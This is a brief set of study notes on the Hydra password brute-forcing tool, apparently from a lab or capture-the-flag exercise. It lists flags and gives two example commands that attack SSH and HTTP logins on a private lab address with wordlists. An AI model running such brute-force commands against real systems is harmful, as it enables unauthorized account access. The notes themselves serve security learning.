# Hydra Notes
- Hydra is a password cracking tool that uses brute force to try passwords entered into the command, or from a wordlist until it either tries all passwords or guesses a password correctly. Hydra supports various protocols to attack.

### Options/Flags:
- ```-l <USER>```: Specifies the username to login with
- ```-P <FILE>```: Specifies a File (wordlist) containing passwords to try
- ```-f```: Exits after the first found login/password pair 
- ```-t <x>```: Specifies the number of tasks running in parallel. Can be up to 64.

- Example with SSH: ```hydra -l peregrin.took -P pippin_mangled.txt 10.0.5.21 -f -t 64 ssh```

- Example with HTTP: ```hydra -l frodo -P frodo_mangled.txt -s 80 -f 10.0.5.21 http-get /admin/``` 

 